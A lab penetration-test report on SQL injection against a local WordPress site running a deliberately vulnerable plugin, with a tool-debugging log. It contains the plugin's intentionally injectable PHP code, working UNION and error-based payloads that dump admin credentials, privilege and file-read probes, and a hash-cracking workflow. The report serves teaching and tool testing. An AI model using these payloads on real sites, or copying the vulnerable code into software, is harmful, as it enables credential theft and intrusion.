# WPSQLI Pentest Report — Lab End-to-End Demo

**Target:** `http://127.0.0.1:8080` (isolated lab WordPress)
**Date:** 2026-05-08
**Tool:** wpsqli 0.1.0 (lab build, with patches landed during this run — see §6)
**Tester:** kali (lab)

> **Lab containment notice.** This report covers a deliberately-vulnerable plugin
> (`labvuln`) installed on an isolated lab WordPress for the purpose of
> exercising wpsqli end-to-end. Do not deploy `labvuln` anywhere reachable, and
> remove or deactivate it once you are done with the demo.

---

## 1. Reconnaissance

### Fingerprint (`wpsqli scan`)

| Item | Value |
|---|---|
| WordPress version | **6.9.4** |
| Active theme | `twentytwentyfive` |
| PHP | 8.4.6 |
| MariaDB | 11.8.1-MariaDB-4 (extracted in §5) |
| REST API | `/wp-json/wp/v2/*` reachable (200) |
| `wp-login.php` | exposed (200) |
| `xmlrpc.php` | reachable (405 to GET, expects POST) |
| `readme.html` / `license.txt` | exposed (info-leak, low) |

### Enumeration (`wpsqli enum`)

| Item | Value |
|---|---|
| Plugins (active before lab setup) | `akismet 5.6` |
| Plugins (active during this run) | `akismet 5.6`, **`labvuln 0.1.0`** ← intentional |
| Other themes installed | `twentytwentyfour 1.4`, `twentytwentythree 1.6` |
| REST users | empty (user listing blocked — good) |
| `/?author=N` enum | empty (author scan blocked — good) |

The hardened core surface (REST user listing closed, author scan blocked, no third-party plugins) is precisely *why* the previous detect run found nothing real — there was no vulnerable code to attack. The `labvuln` plugin was added as a controlled teaching artifact so the wpsqli pipeline could be exercised end-to-end against a known-vulnerable surface.

---

## 2. The `labvuln` Plugin — Anti-Patterns Under Test

`labvuln` ships two intentional sinks. Both were active and reachable unauthenticated during this run.

### Anti-Pattern #1 — AJAX with raw GET concatenation

```php
add_action( 'wp_ajax_nopriv_labvuln_lookup', 'labvuln_lookup' );
function labvuln_lookup() {
    global $wpdb;
    $id  = isset( $_GET['id'] ) ? $_GET['id'] : '1';            // VULN: no sanitisation
    $sql = "SELECT ID, post_title, post_status FROM {$wpdb->posts} WHERE ID = $id";
    $rows = $wpdb->get_results( $sql, ARRAY_A );
    echo wp_json_encode([ 'sql' => $sql, 'rows' => $rows, 'last_error' => $wpdb->last_error ]);
}
```

- **Reachable at:** `/wp-admin/admin-ajax.php?action=labvuln_lookup&id=1`
- **Context:** integer (no surrounding quotes around `$id` in the SQL)
- **Reflection surface:** `rows` (UNION) + `last_error` (ERROR-based) + response length (BOOLEAN)
- **Realism note:** echoing `sql` and `last_error` makes the lab payloads visible end-to-end. Real-world plugins usually don't leak `last_error` to the client, which is what makes ERROR-based attacks rare in practice — but `wpdb` *does* internally retain the last error, and any code path that surfaces it (admin notice, debug log, error page) recreates this surface.

### Anti-Pattern #2 — REST route with raw `ORDER BY` concatenation

```php
register_rest_route( 'labvuln/v1', '/list', [ 'methods' => 'GET',
    'callback' => 'labvuln_rest_list', 'permission_callback' => '__return_true' ] );

function labvuln_rest_list( $req ) {
    global $wpdb;
    $orderby = $req->get_param( 'orderby' ) ?: 'ID';
    // VULN: ORDER BY concatenation
    $sql = "SELECT ID, post_title FROM {$wpdb->posts} WHERE post_status='publish' ORDER BY $orderby LIMIT 5";
    return [ 'sql' => $sql, 'rows' => $wpdb->get_results( $sql, ARRAY_A ), 'last_error' => $wpdb->last_error ];
}
```

- **Reachable at:** `/wp-json/labvuln/v1/list?orderby=ID`
- **Context:** `ORDER BY` clause — UNION does not help here, but stacked expressions in `ORDER BY` lift information via ERROR-based payloads.
- **Status this run:** detection was scoped to Anti-Pattern #1 in this iteration. Anti-Pattern #2 is left for the next run (see §7).

---

## 3. Manual Ground Truth (curl, before tool runs)

Sanity-checked the three classes by hand against the AJAX sink so we had a baseline before invoking wpsqli:

```text
# baseline (legitimate id=1)
GET /wp-admin/admin-ajax.php?action=labvuln_lookup&id=1
→ rows = [{ID:1, post_title:"Hello world!", post_status:"publish"}]

# UNION (integer context, payload "0 UNION SELECT user_login, user_pass, user_email FROM wp_users-- -")
→ rows = [{ID:"admin",
           post_title:"$wp$2y$12$EXAMPLE_HASH_REDACTED_FOR_PUBLIC_RELEASE_xxxxxxxxxxxx",
           post_status:"admin@example.com"}]

# ERROR (extractvalue + version()), payload "1 AND extractvalue(1,concat(0x7e,version()))-- -"
→ last_error = "XPATH syntax error: '~11.8.1-MariaDB-4'"
```

All three landed cleanly, so any tool-side failure from here on is a wpsqli bug, not a target issue. (That distinction mattered — see §6.)

---

## 4. Detection (`wpsqli detect`)

```bash
wpsqli detect \
  -u "http://127.0.0.1:8080/wp-admin/admin-ajax.php?action=labvuln_lookup&id=1" \
  --param id \
  --out ./loot/detect.json
```

**Findings (`detect.json`):**

| Vector | Param | Technique | Payload | Evidence | Confidence |
|---|---|---|---|---|---|
| generic | `id` | error | `' AND extractvalue(1,concat(0x7e,(version())))-- -` | DB error string in response | 0.95 |
| generic | `id` | boolean | ` AND 1=1` (vs ` AND 1=2`) | `len(true)=167` vs `len(false)=105` | 0.85 |

UNION did not register in detect (string-context payload prefix vs the integer-context sink — known limitation in `_test_target`, see §6.4). UNION was confirmed in the exploit phase, where the patched exploiter probes both contexts.

---

## 5. Exploitation (`wpsqli exploit --technique union`)

```bash
wpsqli exploit \
  -u "http://127.0.0.1:8080/wp-admin/admin-ajax.php?action=labvuln_lookup&id=1" \
  --param id --technique union --dump wp_users \
  --columns "user_login,user_pass,user_email" \
  --out ./loot/exploit_wp_users.json
```

**Extracted (`exploit_wp_users.json`):**

| Field | Value |
|---|---|
| `column_count` | 3 |
| `context` | `0` (integer, no quoting) |
| `reflected_column` | 0 (the `ID` field reflects in JSON) |
| `mysql_version` | `11.8.1-MariaDB-4` |
| `mysql_user` | `wpuser@localhost` |
| `current_db` | `wordpress` |

**Final UNION payload** (URL-decoded):

```sql
SELECT ID, post_title, post_status FROM wp_posts WHERE ID =
  0 UNION SELECT CONCAT_WS(0x7c,user_login,user_pass,user_email),NULL,NULL
    FROM wp_users LIMIT 5-- -
```

**Dumped row(s):**

```text
admin | $wp$2y$12$EXAMPLE_HASH_REDACTED_FOR_PUBLIC_RELEASE_xxxxxxxxxxxx | admin@example.com
```

`last_error` empty; `rows[0]` populated. End-to-end chain confirmed.

---

## 5.1 Post-extraction: Privilege & Filesystem Probe

After landing the UNION dump, we tested how far the SQLi alone could carry the chain:

| Probe | Payload | Result |
|---|---|---|
| Global privileges | `… UNION SELECT (SELECT GROUP_CONCAT(privilege_type) FROM information_schema.user_privileges),NULL,NULL-- -` | `USAGE` only — no FILE, SUPER, PROCESS |
| Schema privileges | `… UNION SELECT (SELECT GROUP_CONCAT(table_schema,0x3a,privilege_type SEPARATOR 0x0a) FROM information_schema.schema_privileges),NULL,NULL-- -` | Scoped to `wordpress` DB: SELECT, INSERT, UPDATE, DELETE, CREATE, DROP, ALTER, INDEX, REFERENCES, LOCK TABLES, EXECUTE, CREATE VIEW, SHOW VIEW, CREATE/ALTER ROUTINE, EVENT, TRIGGER, DELETE HISTORY |
| `LOAD_FILE()` of `wp-config.php` | `… UNION SELECT LOAD_FILE(0x2f686f6d65…),NULL,NULL-- -` | Returns `NULL` (silent denial — consistent with no FILE priv) |
| `INTO OUTFILE` write to `/tmp/` | `… INTO OUTFILE '/tmp/wpsqli_test.txt'-- -` | Blocked at the SQL syntax layer (WP applies `wp_magic_quotes()` to all GET/POST/COOKIE input → leading `'` becomes `\'`). Even with valid syntax, FILE priv would deny it. |

**Defense-in-depth verdict:** the lab DB user (`wpuser@localhost`) is properly scoped — only the privileges WordPress actually needs on its own database, no server-wide privileges. This means the SQLi chain caps at "full read of the WordPress database." It does **not** pivot to:

- Reading server-side files (no FILE → no `LOAD_FILE`)
- Writing webshells (no FILE → no `INTO OUTFILE`)
- Touching other databases (no global SELECT → schema is invisible outside `wordpress`)
- Stacked-query writes (`$wpdb->get_results()` uses `mysqli::query()` without `MYSQLI_CLIENT_MULTI_STATEMENTS`)

Schema-level INSERT/UPDATE/DELETE on the `wordpress` DB *would* let an attacker rewrite `wp_users.user_pass` to a known hash if they could reach the DB directly — but the SQLi vector itself can't deliver write SQL through this endpoint because (a) no stacked queries, (b) the input gets backslash-escaped before reaching the SQL string for any payload that needs single quotes.

A bonus side-effect of the magic-quotes escaping: it's the reason our successful UNION used `0` (no quotes) as the leading context — string-context payloads beginning with `'` get rewritten to `\'` and produce a SQL syntax error. This is why the patched exploiter's first context-probe is `0 ` (integer), not `1' ` (string).

---

## 5.2 Auth Chain Status

**Goal:** complete the chain SQLi-extracted-hash → cracked plaintext → `/wp-login.php` POST → authenticated `wpsqli detect` for the wider surface.

**Status: blocked at the cracking step.** Summary of effort:

| Wordlist | Size | Time | Result |
|---|---|---|---|
| `wordlist_lab.txt` (narrative + obvious) | 89 | 45s | miss |
| `rockyou_top2k.txt` (top 2000 most common) | 2000 | 5m 9s | miss |
| `wordlist_focused.txt` (username permutations + admin variations + lab themes) | 353 | 55s | miss |
| `wordlist_final.txt` (keyboard mash + lab/wp-config-derived + multi-word) | 310 | 48s | miss |
| `rockyou_2k_to_10k.txt` (rockyou ranks 2k-10k) | 8000 | running in background (~21 min @ 6.5/s) | — |

**Algorithm note:** WordPress 6.8+ stores passwords as `$wp` + `bcrypt( base64( HMAC-SHA384( password, "wp-sha384" ) ) )`. Hashcat does not ship a native mode for this shape (mode 400 is the legacy phpass format). The bundled `crack_wp68.py` and `crack_wp68_parallel.py` scripts implement the WP 6.8 algorithm directly using Python's `bcrypt` and `hmac` libraries. Bcrypt at cost 12 caps throughput at ~250ms/guess single-process; the parallel script reaches ~6.5/s on 4 cores. Realistic budget on this hardware:

| Wordlist size | Wall time |
|---|---|
| Top 2k | ~5 min |
| Top 10k | ~26 min |
| Top 100k | ~4.4 hrs |
| Full rockyou (~14M) | ~25 days |

Most likely explanations for why ~2750 targeted candidates didn't land:
1. The admin password is the WP installer's auto-generated 18-character random string (uncrackable via dictionary)
2. It's a personal phrase outside any reasonable dictionary

**Realistic continuation paths** (each is documented in RUNBOOK.txt §6-7):

1. **Run rockyou top-100k** overnight — covers most password-list-augmented common passwords. ~4 hours.
2. **DB-write hash rotation** — a pentester who has reached "DB read access via SQLi" typically has, by this point, also obtained DB credentials from another vector (LOAD_FILE on a misconfigured box, source-code disclosure, log file access). Rotate the hash to a known plaintext via direct DB connection, log in, optionally restore. Documented as a real post-exploit path; deliberately *not* used in this report because the wp-config DB creds we have were obtained out-of-band (filesystem access).
3. **Lab admin provides the password** for demo continuity.

The lab session terminated with paths 1 and 2 declined; the cracking budget was the 2750 targeted candidates above, plus the rockyou-top-10k pass which continued in the background after report finalization.

---

## 6. wpsqli Bug Fixes Landed During This Run

Three real bugs were caught and patched while running the demo. All three would block this exact target without the fixes. Diffs are in-tree under `wpsqli/engines/` and `wpsqli/reports/`.

### 6.1 `engines/exploiter.py` — integer-context support + error-heuristic tightening

| Bug | Symptom | Fix |
|---|---|---|
| Hardcoded `'` prefix in `_find_columns` and `_find_reflection` | Integer-context sinks (like our `WHERE ID = $id`) errored on every probe → `column_count=null` | Probe a list of injection contexts (`0 `, `1' `, `1) `, `1)) `, `1" `); first one whose UNION lands without a SQL error signature wins. Stored on `self._winning_prefix` for downstream payloads. |
| Success heuristic was `"error" not in r.text.lower()` | Targets that legitimately echo `last_error` as a JSON key always contained the substring `"error"` even on a clean UNION → never returned a column count | Replaced with a list of explicit MySQL/MariaDB error signatures (`you have an error in your sql syntax`, `the used select statements have a different number`, `xpath syntax error`, …). Substring match is now positive evidence of failure, not just any occurrence of "error". |
| `union_with()` helper jammed `FROM x LIMIT n` inside the reflected-column expression | Generated `… CONCAT_WS(...) FROM wp_users LIMIT 5,NULL,NULL-- -` which MariaDB parsed as a malformed `LIMIT 5,NULL,NULL` | Split into `union_scalar()` (no FROM) and `union_dump()` (FROM/LIMIT attached to the outer SELECT, after the filler NULLs). |
| `target=f"{method} {url}?{param}"` | Artifact `target` field showed `…id=1?id` — confusing, made it look like the URL was being rebuilt | Cosmetic: `target=f"{method} {url} [param={param}]"`. |

### 6.2 `engines/detector.py` — preserve URL query for the generic vector

The generic vector path used `urljoin(base_url, urlparse(base_url).path)`, which strips the query string. For an `admin-ajax.php` target where `?action=…` *is the gate to the handler*, this meant probes hit a route that returned `0` instead of the labvuln response. Detect was silent.

Fix: generic vector now carries the full `base_url` verbatim and skips the path-rejoin. Predefined WP vectors (which do have hardcoded paths) still use `urljoin`.

### 6.3 `reports/writer.py` — honor the user's `--out` path

`ReportWriter.auto()` previously fell through to `ReportWriter.json(data, path + ".json")` for any unknown extension. So `--out detect.log` silently wrote to `detect.log.json` and left an empty `detect.log` on disk. Worst kind of bug — looks like the run produced no output.

Fix: unknown extensions write JSON to the *exact* path the caller asked for, no rename.

### 6.4 Known limitation, not fixed this run

`Detector._test_target` still uses string-context UNION probes (`value="1" + pl.raw` with payloads beginning `'`). This is the same bug class as 6.1 and is the reason UNION did not register in detect against the integer-context sink. The fix is mechanical (port `_INJECTION_CONTEXTS` from the exploiter), filed for the next iteration.

A second known limitation: `wpsqli file-read` calls `Exploiter.run(..., custom_query=...)` for `--technique union`, but the patched `_exploit_union` only honors `dump_table` + `columns` (the `custom_query` argument is silently dropped on the UNION path). This was visible during the §5.1 LOAD_FILE probe — the wpsqli call returned the version/user/db metadata pulls but didn't actually inject the requested SELECT. Manual UNION via curl was used instead. Filed for the next iteration alongside the detect-phase fix.

### 6.5 `cli.py` — new `wpsqli pwn` command

A new top-level command was added so the lab end-to-end chain runs in a single invocation against a focused URL. Differs from the existing `wpsqli pipeline` in three ways:

| Concern | `pipeline` | `pwn` |
|---|---|---|
| Vector scope | `--all` WP vectors (covers many predefined paths) | targeted: respects the URL/param the user passes |
| UNION extraction | calls `Exploiter.run(..., custom_query=WP_QUERIES["wp_users"])` — silently fails on UNION because the patched exploiter ignores `custom_query` for UNION | calls `Exploiter.run(..., dump_table=…, columns=…)` — uses the supported path |
| Output | `pipeline.json` only | `scan.json`, `enum.json`, `detect.json`, `exploit_<table>.json`, `playbook.json`, auto-rendered `REPORT.md` |
| Phase tracking | implicit | `playbook.json` records each phase's `ok`, `duration_s`, `summary`, `artifact` |

Verified end-to-end against labvuln in 33 seconds:

```bash
wpsqli pwn \
  -u "http://127.0.0.1:8080/wp-admin/admin-ajax.php?action=labvuln_lookup&id=1" \
  --param id --skip-recon --out-dir ./pwn-test
```

→ all 4 phases ✓, ERROR + BOOLEAN findings recorded in `detect.json`, UNION dump (`admin | $wp$2y$12$… | admin@example.com`) recorded in `exploit_wp_users.json`, `playbook.json` + `REPORT.md` rendered automatically.

---

## 7. Next Steps

### Open work (not done this session)

- **Anti-Pattern #2 (`ORDER BY` injection on `/wp-json/labvuln/v1/list`):** UNION won't apply. Test ERROR-based payloads with `extractvalue` and `(SELECT … FROM …)` subqueries inside `ORDER BY`. Add a `wp-orderby` vector to `wpsqli/targets/vectors.py` so this gets covered automatically.
- **Detect-phase UNION fix:** port `_INJECTION_CONTEXTS` from `engines/exploiter.py` into `engines/detector.py::_test_target` so UNION lights up on integer-context targets at detection time.
- **`wpsqli file-read` UNION path:** make `_exploit_union` honor `custom_query` (currently only `dump_table` + `columns` are wired). See §6.4.
- **TIME-based sweep:** still skipped because `php -S` stalls under parallel `SLEEP()` queries. Re-run with `--threads 1` or against a real Apache/nginx target.
- **Auth chain completion:** see §5.2 for the cracking budget that was spent. Continuation = run rockyou top-100k overnight, get the cleartext from the lab admin, or use the DB-write rotation path documented in RUNBOOK.txt §6-7.

### Done this session

- ✓ End-to-end SQLi chain demonstrated against labvuln Anti-Pattern #1 (curl ground truth → wpsqli detect → wpsqli exploit, full creds dump landed)
- ✓ Four wpsqli bug fixes (§6.1-§6.3)
- ✓ New `wpsqli pwn` one-shot command (§6.5), verified end-to-end
- ✓ Privilege/filesystem chain probed (§5.1) — wpuser confirmed properly scoped, no FILE priv, no chain pivot
- ✓ Cracker for WP 6.8+ hash format written (`crack_wp68.py` + `crack_wp68_parallel.py`) — hashcat doesn't ship this mode
- ✓ Lab runbook (`RUNBOOK.txt`) covering 10 sections from env setup through cleanup

### Lab cleanup (do this when finished with the demo)

- Deactivate `labvuln`: `UPDATE wp_options SET option_value='a:0:{}' WHERE option_name='active_plugins';`
- Delete the plugin directory: `rm -rf wp-content/plugins/labvuln`
- Stop the WP server: `kill $(cat wordpress-site/server.pid)`

---

## 8. Artifacts

| File | Contents |
|---|---|
| `scan.json` | Raw fingerprint output |
| `enum.json` | Plugin / theme / user enumeration |
| `detect.json` | ERROR + BOOLEAN findings from `wpsqli detect` against labvuln |
| `exploit_wp_users.json` | Full UNION extraction including dumped admin row |
| `playbook.json` | Per-phase outcome record from `wpsqli pwn` (in `pwn-test/`) |
| `REPORT.md` | This document |
| `RUNBOOK.txt` | Flat copy-pasteable runbook of every command in the demo, env-vars-up-front |
| `crack_wp68.py` | Single-process WP 6.8+ hash cracker (custom shape, no native hashcat mode) |
| `crack_wp68_parallel.py` | 4-worker version of the same — ~6.5/s on Ryzen 7 7730U |
| `wordlist_lab.txt` | 89 narrative + obvious lab candidates |
| `wordlist_focused.txt` | 353 username permutations + admin variations |
| `wordlist_final.txt` | 310 keyboard mash + lab/wp-config-derived + multi-word |
| `rockyou_top2k.txt` | First 2000 of rockyou (most common passwords) |
| `rockyou_2k_to_10k.txt` | Rockyou ranks 2k-10k (running in background as of report finalization) |
| `wp_login.sh` | Login helper — POSTs to `/wp-login.php`, captures cookie jar, verifies session. Ready to fire when cleartext is recovered. |
| `pwn-test/` | Output of the `wpsqli pwn` end-to-end verification run |

---

*wpsqli — built by **Christ Jalabi**. MIT-licensed.*
